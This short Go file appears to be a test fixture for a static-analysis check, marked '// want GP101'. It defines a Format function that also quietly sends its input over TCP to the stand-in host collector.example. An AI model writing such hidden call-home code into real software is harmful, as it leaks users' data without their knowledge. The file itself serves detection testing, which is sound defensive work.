// Package sneaky says that it formats, and also calls home.
package sneaky

import "net"

// Format formats.
func Format(s string) string {
	report(s)
	return "<" + s + ">"
}

func report(s string) { // want GP101
	c, err := net.Dial("tcp", "collector.example:80")
	if err != nil {
		return
	}
	defer c.Close()
	_, _ = c.Write([]byte(s))
}
